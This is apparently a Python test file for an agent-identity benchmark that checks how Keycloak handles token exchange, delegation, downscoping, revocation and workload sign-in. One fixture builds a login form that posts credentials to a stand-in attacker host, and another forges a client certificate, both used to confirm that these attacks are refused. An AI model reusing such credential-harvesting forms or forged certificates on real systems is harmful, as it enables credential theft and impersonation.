import tempfile
import time
import unittest
from functools import cached_property
from pathlib import Path
from unittest import mock

from agent_identity_bench import certificate, credentials, keycloak, web
from agent_identity_bench.checks import CHECKS, Context, run_all
from agent_identity_bench.jose import PrivateKey, claims_unverified
from agent_identity_bench.keycloak import Admin, KeycloakSystem, clients, new_secrets, set_up
from agent_identity_bench.server import ToolServer, remote_tool
from agent_identity_bench.system import MODES, Refused, SystemFailure
from agent_identity_bench.credentials import CERTIFICATES, ELSEWHERE, KUBERNETES, NAMED, SECRET, SPIFFE, X509
from tests.certificates import ROOT_NAME, TlsServer, root
from tests.fake_keycloak import FakeKeycloak, Handler, identifier
from tests.fake_platform import FakePlatform
from tests.keys import key
from tests.test_checks import having
from tests.test_server import serve

ALL = {item.id for item in CHECKS}


class Bench:
    """The stand-in, both tools as HTTP servers, and the adapter between them."""

    def __init__(self, test, mode="delegation", introspect=True, sender_constrained=True, downscope=False, sign_in=SECRET,
                 platform=None, **options):
        self.fake = FakeKeycloak(**options)
        serve(test, self.fake)
        self.secrets = new_secrets()
        self.admin = Admin(self.fake.url, "admin", "pw", self.fake.clock)
        set_up(self.admin, self.secrets, 30, downscope, sign_in, ROOT_NAME)
        tls = None
        if sign_in in CERTIFICATES:
            folder = tempfile.TemporaryDirectory()
            test.addCleanup(folder.cleanup)
            authority = Path(folder.name) / "authority"
            authority.write_text(root(time.time() - 10, time.time() + 3600))
            server = TlsServer(Handler, authority, self.fake)
            serve(test, server)
            tls = server.url, authority
            file = []

            def step(name, authorities):
                """What Keycloak has in its file it knows of when it is started, and not before."""
                file.append(authorities) if name == "trust" else server.trust(file[-1])
        self.platform = self.fake.platform = FakePlatform(sign_in, self.fake.clock, self.secrets, self.fake.issuer.url, **(platform or {}))
        self.platform.keycloak = step if tls else None
        realm = f"{self.fake.url}/realms/aib"
        urls = {}
        for name in ("records", "billing"):
            tool = remote_tool(name, realm, f"{realm}/protocol/openid-connect/certs",
                               f"{realm}/protocol/openid-connect/token/introspect" if introspect else None,
                               self.secrets[name], clock=self.fake.clock)
            tool.base_url = urls[name] = serve(test, ToolServer(("127.0.0.1", 0), tool))
        ready = iter([key(f"kc-{n}") for n in range(3)])
        with mock.patch.object(PrivateKey, "generate", lambda: next(ready)):
            self.system = KeycloakSystem(self.fake.url, urls, self.secrets, self.admin, mode=mode, lifetime=30,
                                         sender_constrained=sender_constrained, downscoped=downscope, clock=self.fake.clock,
                                         sign_in=sign_in, credential=None if sign_in == SECRET else self.platform.credential, tls=tls)

    def findings(self, hops):
        return run_all(Context(self.system, hops))


class AdapterTests(unittest.TestCase):
    """The adapter against the stand-in. What passes here says the plumbing works, not that Keycloak passes."""

    def test_one_agent_gets_through_and_the_log_gap_is_reported_as_a_gap(self):
        findings = Bench(self).findings(1)
        self.assertEqual(having(findings, "error"), set())
        self.assertEqual(having(findings, "fail"), {"call-traced", "requests-told-apart"})
        self.assertIn("did not record which token", findings["call-traced"].detail)

    def test_with_linked_events_every_check_can_pass(self):
        self.assertEqual(having(Bench(self, link_events=True, single_hop=False).findings(2), "pass"), ALL)

    def test_a_refused_second_hop_leaves_every_check_unsupported(self):
        findings = Bench(self).findings(2)
        self.assertEqual(having(findings, "unsupported"), ALL)
        self.assertIn("researcher exchanges its token for one records accepts: invalid_request: Invalid may_act claim",
                      findings["user-kept"].detail)

    def test_the_other_modes_reach_the_tool(self):
        for mode in ("passthrough", "exchange"):
            with self.subTest(mode=mode):
                findings = Bench(self, mode, link_events=True).findings(2)
                self.assertEqual(having(findings, "error") | having(findings, "unsupported"), set())
                self.assertIn("caller-named", having(findings, "fail"))
        self.assertEqual(set(MODES), {"passthrough", "exchange", "delegation"})

    def test_tools_that_check_offline_let_a_withdrawn_request_run_to_its_expiry(self):
        finding = Bench(self, introspect=False).findings(1)["revocation-stops-calls"]
        self.assertEqual((finding.outcome, finding.seconds), ("fail", 30))

    WIDER = ("widen-scope", "widen-audience")

    def test_the_downscoping_policy_stops_an_agent_from_asking_for_more(self):
        wider = {"scope-not-widened", "audience-not-widened"}
        for mode, hops in (("delegation", 1), ("exchange", 1), ("exchange", 2)):
            with self.subTest(mode=mode, hops=hops):
                self.assertLessEqual(wider, having(Bench(self, mode, faults=self.WIDER).findings(hops), "fail"))
                findings = Bench(self, mode, faults=self.WIDER, downscope=True).findings(hops)
                self.assertLessEqual(wider, having(findings, "pass"))
                self.assertEqual(having(findings, "unsupported") | having(findings, "error"), set())
                self.assertIn("not present in the initial access token", findings["scope-not-widened"].detail)

    def test_unbound_tokens_are_what_they_are(self):
        findings = Bench(self, sender_constrained=False).findings(1)
        self.assertLessEqual({"stolen-token", "replayed-request"}, having(findings, "fail"))


class SignInTests(unittest.TestCase):
    """The agents signing in with what their platform gives them."""

    def test_no_check_comes_out_differently_for_it(self):
        with_secret = {name: f.outcome for name, f in Bench(self).findings(1).items()}
        for way, method in ((KUBERNETES, "federated-jwt"), (SPIFFE, "federated-jwt"), (NAMED, "client-x509")):
            with self.subTest(way=way):
                bench = Bench(self, sign_in=way)
                self.assertEqual({name: f.outcome for name, f in bench.findings(1).items()}, with_secret)
                self.assertEqual({e["details"]["client_auth_method"] for e in bench.fake.sign_ins}, {method})

    def test_a_client_can_be_told_another_authority_and_back(self):
        bench = Bench(self, sign_in=NAMED)
        credential, attributes = bench.platform.credential("planner"), lambda: bench.fake.clients["planner"]["attributes"]
        before = dict(attributes())
        undo = bench.system.name_authority("planner", "O=other")
        self.assertEqual(attributes(), {**before, "x509.casubjectdn": "O=other"})
        with self.assertRaises(Refused):
            bench.system.sign_in_as("planner", credential)
        undo()
        self.assertEqual(attributes(), before)
        bench.system.sign_in_as("planner", credential)

    def test_a_client_with_a_certificate_names_its_subject_and_its_authority(self):
        for way in CERTIFICATES:
            made = {c["clientId"]: c for c in clients(new_secrets(), way, ROOT_NAME)}
            for agent in ("planner", "researcher", "outsider"):
                self.assertNotIn("secret", made[agent])
                self.assertEqual(made[agent]["clientAuthenticatorType"], "client-x509")
                self.assertEqual({name: value for name, value in made[agent]["attributes"].items() if name.startswith("x509")},
                                 {"x509.subjectdn": credentials.distinguished_name(way, agent), "x509.casubjectdn": ROOT_NAME,
                                  "x509.allow.regex.pattern.comparison": "false"})
            self.assertTrue(all("secret" in made[name] for name in ("portal", "records", "billing")))
            with self.assertRaisesRegex(SystemFailure, "has to be told whose"):
                clients(new_secrets(), way)
        self.assertEqual(Bench(self, sign_in=X509).fake.providers, {}, "the realm itself is told of no platform")

    def test_a_proof_keycloak_does_not_take_is_a_mistake_of_ours_and_no_answer(self):
        bench = Bench(self)
        bench.fake.grant = lambda *_: (400, {"error": "invalid_request", "error_description": "DPoP HTTP URL mismatch"})
        with self.assertRaisesRegex(SystemFailure, "DPoP HTTP URL mismatch"):
            bench.system.exchange("planner", "token", None, "records", ["records.read"])

    def test_a_certificate_goes_to_the_address_that_takes_one_and_no_further(self):
        bench = Bench(self, sign_in=NAMED)
        bench.system.own_token("planner")
        bench.system._tls = None
        with self.assertRaisesRegex(SystemFailure, "can only be shown over TLS"):
            bench.system.own_token("planner")

    def test_a_refused_handshake_is_a_refusal_only_where_that_was_asked(self):
        bench = Bench(self, sign_in=NAMED)
        real = bench.platform.credential("planner")
        fake = certificate.forged(real, key("other")) + certificate.private_key(key("other"))
        with self.assertRaisesRegex(Refused, "^tls: "):
            bench.system.sign_in_as("planner", fake)
        self.assertEqual(bench.system.sign_in_log(), [], "it never got as far as Keycloak's own code")
        bench.system._credential = lambda _agent: fake
        with self.assertRaisesRegex(SystemFailure, "the server ended the handshake"):
            bench.system.own_token("planner")

    def test_the_realm_trusts_the_platform_and_the_agents_have_no_secret(self):
        for way, name in ((KUBERNETES, "system:serviceaccount:aib:"), (SPIFFE, "spiffe://aib.local/ns/aib/sa/")):
            made = {c["clientId"]: c for c in clients(new_secrets(), way)}
            for agent in ("planner", "researcher", "outsider"):
                self.assertNotIn("secret", made[agent])
                self.assertEqual(made[agent]["attributes"]["jwt.credential.sub"], name + agent)
                self.assertEqual(made[agent]["attributes"]["jwt.credential.issuer"], keycloak.trusted(way)["alias"])
                self.assertEqual(made[agent]["attributes"]["standard.token.exchange.enabled"], "true")
            self.assertTrue(all("secret" in made[name] for name in ("portal", "records", "billing")))
        self.assertEqual(Bench(self).fake.providers, {})

    def test_a_credential_that_is_not_taken_is_a_refusal_only_where_that_was_asked(self):
        for way, code in ((SECRET, "unauthorized_client"), (KUBERNETES, "invalid_client")):
            system = Bench(self, sign_in=way).system
            other = system._credential("outsider")
            with self.assertRaisesRegex(Refused, code):
                system.sign_in_as("planner", other)
            system._credential = lambda _agent, wrong=other: wrong
            with self.assertRaisesRegex(SystemFailure, code):
                system.own_token("planner")

    def test_a_client_set_up_wrong_is_never_a_refused_credential(self):
        """Keycloak has one code for a wrong secret and for a client that may not do this. The status tells them apart."""
        bench = Bench(self)
        with mock.patch.object(bench.fake, "grant", lambda *_: bench.fake.error(400, "unauthorized_client", "Client not enabled")), \
                self.assertRaisesRegex(SystemFailure, "Client not enabled"):
            bench.system.sign_in_as("planner", "whatever")

    def test_the_log_says_what_keycloak_kept_of_the_credential(self):
        for way, workload, named in ((SECRET, None, False), (KUBERNETES, "system:serviceaccount:aib:planner", True),
                                     (SPIFFE, "spiffe://aib.local/ns/aib/sa/planner", False)):
            with self.subTest(way=way):
                bench = Bench(self, sign_in=way)
                credential = bench.platform.credential("planner")
                bench.system.sign_in_as("planner", credential)
                with self.assertRaises(Refused):
                    bench.system.sign_in_as("planner", bench.platform.credential("outsider"))
                good, bad = bench.system.sign_in_log()
                self.assertEqual((good["outcome"], good["client"], good["workload"]), ("ok", "planner", workload))
                self.assertEqual(good["credential_id"], credentials.claims(credential).get("jti"))
                self.assertEqual(good["credential_id"] is not None, named)
                self.assertNotEqual(bad["outcome"], "ok")
                self.assertEqual(bad["workload"], workload and workload.replace("planner", "outsider"))

    def test_trust_is_taken_away_and_given_back(self):
        for way in (SECRET, KUBERNETES, SPIFFE, *CERTIFICATES):
            with self.subTest(way=way):
                bench = Bench(self, sign_in=way)
                credential = bench.platform.credential("planner")
                give_back = bench.system.distrust("planner")
                with self.assertRaises(Refused):
                    bench.system.sign_in_as("planner", credential)
                give_back()
                bench.system.sign_in_as("planner", credential)

    def test_the_stand_in_refuses_in_keycloaks_words(self):
        bench = Bench(self, sign_in=SPIFFE)
        with self.assertRaisesRegex(Refused, "Invalid token audience"):
            bench.system.sign_in_as("planner", bench.platform.credential("planner", ELSEWHERE))
        credential = bench.platform.credential("researcher")
        bench.fake.clock.sleep(301)
        with self.assertRaisesRegex(Refused, "issued too far in the past"):
            bench.system.sign_in_as("researcher", credential)
        bench.fake.clock.sleep(600)
        with self.assertRaisesRegex(Refused, "Token is not active"):
            bench.system.sign_in_as("researcher", credential)


class RequestTests(unittest.TestCase):
    @cached_property
    def bench(self):
        return Bench(self)

    def test_the_users_consent_is_asked_for_by_name(self):
        system = self.bench.system
        token = system.login("alice", "planner", ["records.read"], True)
        claims = claims_unverified(token)
        self.assertEqual(claims["may_act"], {"sub": identifier("service-account-planner")})
        self.assertEqual(system.names[claims["sub"]], "alice")
        self.assertEqual(self.bench.fake.sign_in_fields, [["password", "username"]])

    def test_the_users_token_is_also_for_the_tool_its_scope_reaches(self):
        self.assertEqual(claims_unverified(self.bench.system.login("alice", "planner", ["records.read"], True))["aud"], ["planner", "records"])

    def test_without_the_permission_the_login_succeeds_and_nothing_may_act(self):
        self.bench.fake.permission = False
        self.assertNotIn("may_act", claims_unverified(self.bench.system.login("alice", "planner", ["records.read"], True)))

    def test_a_wrong_password_is_a_failure_and_not_a_refusal(self):
        self.bench.system._secret = {**self.bench.secrets, "alice": "wrong"}
        with self.assertRaisesRegex(SystemFailure, "password of alice was not accepted"):
            self.bench.system.login("alice", "planner", ["records.read"], True)

    def test_a_wrong_client_secret_is_a_failure_and_not_a_refusal(self):
        self.bench.system._secret = {**self.bench.secrets, "planner": "wrong"}
        with self.assertRaisesRegex(SystemFailure, "unauthorized_client"):
            self.bench.system.own_token("planner")

    def test_the_password_is_sent_nowhere_but_to_keycloak(self):
        page = '<form method="post" action="http://evil.invalid/x"><input name="username"><input name="password"></form>'
        with mock.patch.object(web.Browser, "request", return_value=web.Response(200, {}, page.encode(), self.bench.fake.url)) as sent:
            with self.assertRaisesRegex(SystemFailure, "another host: http://evil.invalid/x"):
                self.bench.system.login("alice", "planner", [], True)
        self.assertEqual(sent.call_count, 1)

    def test_an_answer_that_is_an_outage_is_a_failure(self):
        for status, body in ((503, b"{}"), (500, b'{"error": "unknown_error"}'), (200, b"{}"), (200, b"[]")):
            with self.subTest(status=status, body=body), \
                    mock.patch.object(web.Browser, "request", return_value=web.Response(status, {}, body, "http://kc/token")), \
                    self.assertRaises(SystemFailure):
                self.bench.system.own_token("planner")

    def test_an_error_on_the_redirect_is_keycloaks_refusal(self):
        with self.assertRaisesRegex(Refused, "invalid_scope: no"):
            keycloak._code(f"{keycloak.REDIRECT}?state=s&error=invalid_scope&error_description=no", "s")
        for query in ("state=other&code=c", "state=s"):
            with self.subTest(query=query), self.assertRaises(SystemFailure):
                keycloak._code(f"{keycloak.REDIRECT}?{query}", "s")

    def test_names_are_looked_up_exactly(self):
        with self.assertRaisesRegex(SystemFailure, "0 entries with clientId plan"):
            self.bench.admin.client_id("plan")
        self.assertEqual(self.bench.admin.client_id("planner"), identifier("planner"))

    def test_an_event_log_that_may_be_cut_short_is_not_used(self):
        self.bench.system.login("alice", "planner", ["records.read"], True)
        with mock.patch.object(keycloak, "EVENT_CAP", 1), self.assertRaisesRegex(SystemFailure, "no longer be read whole"):
            self.bench.system.issuer_log()


class RealmTests(unittest.TestCase):
    def test_a_realm_as_it_comes_has_no_policy_and_says_nothing_of_who_comes_next(self):
        fake = Bench(self).fake
        self.assertEqual((fake.policies, [s["name"] for s in fake.scopes if s["name"].startswith("reaches-")]), ([], []))

    def test_the_realm_itself_says_whether_it_is_downscoped(self):
        bench = Bench(self, downscope=True)
        self.assertEqual((Bench(self).admin.is_downscoped(), bench.admin.is_downscoped()), (False, True))
        bench.fake.policies[0]["enabled"] = False
        self.assertFalse(bench.admin.is_downscoped())

    def test_in_a_downscoped_realm_only_the_first_agent_reaches_the_second_and_no_token_says_so(self):
        fake = Bench(self, downscope=True).fake
        hidden = [s for s in fake.scopes if s["attributes"]["include.in.token.scope"] == "false"]
        self.assertEqual([s["name"] for s in hidden], ["reaches-researcher"])
        self.assertEqual([n for n, c in fake.clients.items() if "reaches-researcher" in c.get("defaultClientScopes", [])], ["planner"])
        self.assertEqual(fake.profiles[0]["executors"][0]["executor"], "downscope-assertion-grant-enforcer")

    def test_the_agents_can_exchange_and_the_portal_asks_for_consent(self):
        made = {c["clientId"]: c for c in clients(new_secrets())}
        for name in ("planner", "researcher", "outsider"):
            self.assertEqual(made[name]["attributes"], {"standard.token.exchange.enabled": "true"})
            self.assertTrue(made[name]["serviceAccountsEnabled"])
        self.assertTrue(made["portal"]["consentRequired"])
        self.assertIn("delegation:client", made["portal"]["optionalClientScopes"])
        self.assertTrue(all(c["fullScopeAllowed"] is False and c["publicClient"] is False for c in made.values()))

    def test_only_the_agents_in_the_chain_may_act_for_a_user(self):
        bench = Bench(self)
        created = dict(bench.fake.created)
        policy = next(body for path, body in bench.fake.created if path.endswith("/policy/client"))
        self.assertEqual(policy["clients"], [identifier("planner"), identifier("researcher")])
        self.assertTrue(created[""]["adminPermissionsEnabled"])
        self.assertIn("TOKEN_EXCHANGE_ERROR", created[""]["enabledEventTypes"])

    def test_every_secret_is_random_and_different(self):
        first, second = new_secrets(), new_secrets()
        self.assertEqual(len(set(first.values()) | set(second.values())), 2 * len(first))
